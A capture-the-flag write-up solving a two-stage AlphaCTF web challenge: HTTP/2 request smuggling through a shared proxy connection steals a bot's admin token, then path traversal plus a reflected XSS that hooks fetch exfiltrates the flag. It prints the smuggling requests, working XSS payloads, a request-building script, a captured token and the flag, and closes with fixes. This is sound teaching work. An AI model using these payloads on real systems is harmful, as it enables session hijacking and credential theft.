# Cite 6 Resto — AlphaCTF Writeup

## 1. Overview

This challenge is a two-stage web exploit:

1. **Stage 1** abuses a custom HTTP/2 → HTTP/1.1 proxy (`edge`) to steal the stage-1 bot’s admin/support token using request smuggling.
2. **Stage 2** abuses the staff app’s review submission and an XSS on the reservation status page to capture the real flag passed to the staff bot’s `try_bot_login()`.

The interesting part is that stage 2 does not require creating a real ticket. The staff review `id` is arbitrary, and the browser normalizes `/tickets/../login` to `/login`. That lets us send the staff bot to its login page and then redirect it to our XSS after it logs in.

---

## 2. Architecture

The deployment looked like this:

```text
Internet
   |
   v
TLS nginx stream :9305
   |
   v
edge (Go, HTTP/2 -> HTTP/1.1)
   |
   v
nginx :8080
   |-- /bot/login  -> staff:8002
   |-- /internal/  -> 403
   |-- /fr/        -> app:8000 (cached)
   `-- /           -> app:8000
```

Two Flask apps:

- **Reservation app** (`app:8000`) — login, reservations, status page, bot token.
- **Staff app** (`staff:8002`) — tickets, reviews, admin login, `/vault`.

There is also a staff bot that polls `/internal/reviews` and visits submitted ticket references with a Playwright browser.

---

## 3. Stage 1 — stealing the bot token

### 3.1 The bug

The `edge` proxy accepts HTTP/2 from the client and translates requests to HTTP/1.1 for nginx. It keeps **one shared upstream connection** for all clients and protects it with a mutex.

For every request it writes:

```http
METHOD PATH HTTP/1.1
Host: ...
<client headers>
Connection: keep-alive

<body>
```

The important detail is that it forwards the body **after** its own headers without independently validating the HTTP framing. If we send:

```http
content-length: 0
```

and put HTTP requests inside the body, nginx treats the body bytes as the **next pipelined requests**, not as the body of our outer request.

### 3.2 The stage-1 bot

The reservation bot sends this every 5 seconds through `edge`:

```http
GET /dashboard HTTP/1.1
Host: resto.cite6.local
cookie: session=<ADMIN_SESSION>
user-agent: cite6-resto-bot/1.0
```

That is a reliable source of an authenticated request.

### 3.3 The smuggling payload

We sent one HTTP/2 request with `content-length: 0` and this body:

```http
GET /status?msg=S1 HTTP/1.1
Host: x

GET /api/me HTTP/1.1
X-Pad: 
```

The first smuggled request is complete and harmless. The second is deliberately incomplete:

- It has no `Host`.
- It has no final `\r\n\r\n`.
- `X-Pad` does not end with a newline.

After our outer request, nginx processes `GET /status?msg=S1` and sends a response. `edge` only reads the response for the outer request, so the `S1` response stays queued.

Then the stage-1 bot’s next `/dashboard` request arrives and completes our partial request:

```http
GET /api/me HTTP/1.1
X-Pad: GET /dashboard HTTP/1.1
Host: resto.cite6.local
cookie: session=<ADMIN_SESSION>
user-agent: cite6-resto-bot/1.0
Connection: keep-alive

```

So:

- Our path is `/api/me`.
- The bot’s request line becomes the value of `X-Pad`.
- The bot’s `Host` and `cookie` headers become headers of our `/api/me` request.

The app authenticates it as `resto-bot` and returns:

```json
{"role":"admin","token":"...","user":"resto-bot"}
```

`edge` gives the bot the queued `S1` response, so the bot does not notice. Our next request reads the queued `/api/me` response.

### 3.4 Timing

The bot polls every 5 seconds. The exploit sequence was:

1. Send the smuggling request.
2. Wait about `5 - 0.2 = 4.8` seconds.
3. Send one normal request.
4. Read the `/api/me` JSON.

If the follow-up request is sent too early, it completes the partial request without the bot’s cookie. In that case we reset the upstream connection and retry.

### 3.5 Result

The token obtained for the final instance was:

```text
F2ClQwAkiRcKCWOEM4MvKJTgM_9O2YF5
```

This is also the staff `SUPPORT_TOKEN` with the `ticket:create` scope.

The reusable stage-1 script is in `exploit_stage1.py`.

---

## 4. Stage 2 — from support token to the flag

### 4.1 The intended staff flow

The staff app has:

- `POST /reviews/submit` — requires the support token.
- The `id`/`ticket_ref` field is **not validated**.
- The staff bot constructs:

```text
http://staff:8002/tickets/<id>
```

and navigates there with a browser.

Because browsers normalize dot segments, an `id` such as:

```text
../login?return_to=...
```

turns the URL into:

```text
http://staff:8002/login?return_to=...
```

So no real ticket is needed. The bot goes to its login page, logs in with the admin credentials from `bootstrap.json`, and follows `return_to`.

### 4.2 The XSS

The reservation status page renders the `msg` parameter with `|safe`:

```html
<div>{{ msg|safe }}</div>
```

That gives reflected XSS on the reservation origin.

The XSS overrides `fetch`. When the staff bot reaches the status page, the URL contains `/status`, so the bot calls:

```js
fetch('/bot/login', {
  method: 'POST',
  credentials: 'include',
  headers: {'content-type': 'application/json'},
  body: JSON.stringify({token: FLAG})
})
```

Our overridden `fetch` parses `o.body`, extracts `token`, and exfiltrates it through the stage-1 app.

### 4.3 The exact payload used

```html
<script>let F=fetch;fetch=async(u,o)=>{try{if(o&&typeof o.body==='string'){let t=JSON.parse(o.body).token;if(t){await F('/login/token',{method:'POST',credentials:'include',body:new URLSearchParams('token=F2ClQwAkiRcKCWOEM4MvKJTgM_9O2YF5')});await F('/reserve',{method:'POST',credentials:'include',body:new URLSearchParams({day:'x',meal:'Lunch',note:t})});}}}catch(e){}return F(u,o)};</script>
```

It does three things:

1. Reads the flag from the bot’s `/bot/login` body.
2. Logs the XSS context into the stage-1 app using `/login/token`.
3. Stores the flag through `/reserve` as a reservation note.

The original `fetch` is called afterwards, so the bot’s login still succeeds.

### 4.4 Building the final review request

```python
payload = """<script>let F=fetch;fetch=async(u,o)=>{try{if(o&&typeof o.body==='string'){let t=JSON.parse(o.body).token;if(t){await F('/login/token',{method:'POST',credentials:'include',body:new URLSearchParams('token=F2ClQwAkiRcKCWOEM4MvKJTgM_9O2YF5')});await F('/reserve',{method:'POST',credentials:'include',body:new URLSearchParams({day:'x',meal:'Lunch',note:t})});}}}catch(e){}return F(u,o)};</script>"""

status_url = (
    "https://cite-6-resto-5467e21bad37.challs.alphabit.club:9305/status/?msg="
    + urllib.parse.quote(payload, safe="")
)
ref = "../login?return_to=" + urllib.parse.quote(status_url, safe="")
```

Then:

```http
POST /reviews/submit
Content-Type: application/x-www-form-urlencoded

token=F2ClQwAkiRcKCWOEM4MvKJTgM_9O2YF5&id=<ref>
```

The staff portal used for this request was:

```text
https://cite-6-resto-staff-5467e21bad37.challs.alphabit.club:9092
```

### 4.5 Reading the flag

After the bot processed the review, the flag was in the stage-1 reservations:

```http
GET /api/admin/reservations
Authorization: Bearer F2ClQwAkiRcKCWOEM4MvKJTgM_9O2YF5
```

Response:

```json
{
  "reservations": [
    {
      "day": "x",
      "meal": "Lunch",
      "note": "Alphactf{i_thought_cite_6_resto_is_unhackable_but_apparently_you_are_a_rael_hacker}",
      "status": "Confirmed",
      "user": "resto-bot"
    }
  ],
  "role": "admin",
  "total": 1,
  "user": "resto-bot"
}
```

---

## 5. What we tried before the final chain

This challenge had a few dead ends, mostly around the staff portal being internal.

### 5.1 Staff portal exposure

The handout README says the Staff Portal is at `localhost:9092`. In the remote instance:

- The instancer API initially listed only the reservation portal on `9305`.
- `http://HOST:9092/` and `https://HOST:9092/` returned the platform’s generic Go `404 page not found`, not the Flask staff app.
- Port scans and HTTP/HTTPS probes of the instance gateway’s open ports did not find the Flask staff app.
- Host/SNI variants such as `staff.HOST`, `web-cite-6-resto...`, and the static challenge hostnames did not route to staff.

Eventually the author confirmed the Staff Portal was supposed to be exposed at:

```text
https://cite-6-resto-staff-<instance-id>.challs.alphabit.club:9092/
```

That was the missing link.

### 5.2 Trying to reach `/reviews/submit` through nginx

Nginx only proxies the exact path `/bot/login` to staff. We tried to abuse the difference between nginx’s normalized URI and Werkzeug’s routing:

- dot segments: `/reviews/submit/../../bot/login`
- encoded slashes: `%2f`, `%2F`
- encoded dots: `%2e%2e`
- literal and encoded `#` and `?`
- absolute URIs
- duplicate slashes
- semicolons and path parameters
- control characters, NUL, backslashes
- path fuzzing with thousands of combinations

The main blocker is that nginx and Werkzeug both decode and truncate at the same `#`/`?`, and Werkzeug does not normalize dot segments. We could reach staff paths that match a path converter (such as `/tickets/<path>`), but not an exact route like `/reviews/submit`.

### 5.3 Request smuggling against staff

We also tried to make nginx’s `/bot/login` proxy send a second request to staff:

- `content-length: 0` body pipelining
- GET requests with a body
- duplicate `Content-Length`
- chunked bodies
- header injection attempts

None of these produced a second request to `/reviews/submit`. Nginx either consumed the body or forwarded it with a matching `Content-Length`.

### 5.4 Ticket URL restrictions

At one point we tried the original ticket-based chain:

```text
POST /tickets
url=http://nginx:8080/status/?msg=<xss>
```

The remote staff app rejected it with “URL host is not allowed.”

The handout compose uses:

```yaml
ALLOWED_URL_SUFFIXES: "127.0.0.1,localhost,nginx"
```

but the remote deployment allowed:

- `127.0.0.1`
- hosts ending in `.challs.alphabit.club`

It did **not** allow `nginx` or `localhost`.

That was actually the key to the final exploit: instead of redirecting the bot to `http://nginx:8080/...`, we redirected it to the public reservation portal:

```text
https://cite-6-resto-5467e21bad37.challs.alphabit.club:9305/status/?msg=<xss>
```

The public portal has a valid Let’s Encrypt certificate for `*.challs.alphabit.club`, so the bot’s Chromium loaded it without an HTTPS error, and the XSS ran.

---

## 6. Smaller payload variant

We also tested a shorter payload that avoids the support token entirely by registering a throwaway user:

```html
<script>F=fetch;fetch=async(a,b)=>{t=JSON.parse(b.body).token;await F('/register',{method:'POST',body:new URLSearchParams('username=z9&password=x')});await F('/reserve',{method:'POST',body:new URLSearchParams({day:'x',meal:'Lunch',note:t})});return F(a,b)}</script>
```

It works as follows:

- `/register` creates user `z9` and sets a session.
- `/reserve` stores the flag as a note.
- The flag is read from `/api/admin/reservations`; the `user` field is `z9`.

This version is 265 characters raw and fits under the 500-character ticket URL limit when URL-encoded with the public host.

---

## 7. Root causes and possible fixes

### 7.1 Edge proxy request smuggling

The edge proxy should not allow a client body to become pipelined requests on the shared upstream connection.

Suggested fixes:

- Reject request bodies for methods that should not have them.
- Always generate `Content-Length` from the actual received body.
- Do not share an upstream connection across unrelated clients.
- Validate h2 headers/paths and normalize framing at the proxy boundary.

### 7.2 Arbitrary review `id`

The staff app accepts an arbitrary `ticket_ref` and the bot builds a URL by string concatenation:

```python
url = f"{APP_URL}/tickets/{ref}"
```

This allows path traversal to `/login` and arbitrary redirects.

Suggested fix:

- Require the review ID to be numeric and correspond to a real ticket.
- Do not build URLs by concatenating untrusted refs.
- Use a path-safe identifier.

### 7.3 `msg|safe` on the status page

The status page renders user input with `|safe`, giving XSS.

Suggested fix:

- Escape `msg`.
- Or use a strict CSP.
- Or only allow a fixed set of status messages.

### 7.4 Allowed URL suffixes

Allowing any `*.challs.alphabit.club` host let us redirect the bot to the public reservation portal. The allowlist should be as narrow as possible, e.g. only the internal service names actually needed.

### 7.5 Missing Staff Portal link

The infra/instancer config initially did not expose the Staff Portal URL. The author confirmed this was an infrastructure oversight. The final URL format was:

```text
https://cite-6-resto-staff-<instance-id>.challs.alphabit.club:9092/
```

---

## 8. Reproduction checklist

1. Start the instance and get the reservation hostname.
2. Run the stage-1 smuggling exploit to get the bot/support token.
3. Open the staff portal at `cite-6-resto-staff-<id>.challs.alphabit.club:9092`.
4. Build the XSS payload and the `return_to` URL using the public reservation host.
5. Submit the review with `id=../login?return_to=<encoded status URL>`.
6. Wait for the staff bot to process the review.
7. Read `/api/admin/reservations` with the support token.
8. Submit the flag.

---

## 9. Final flag

```text
Alphactf{i_thought_cite_6_resto_is_unhackable_but_apparently_you_are_a_rael_hacker}
```

---

## 10. Files included

- `cite-6-resto.md` — this writeup.
- `scripts/exploit_stage1.py` — stage-1 HTTP/2 smuggling token theft.
- `scripts/solve_cite6.py` — complete stage-2 exploit once the staff portal is reachable.
- `scripts/h2tls.py` — minimal HTTP/2-over-TLS client used by the scripts.
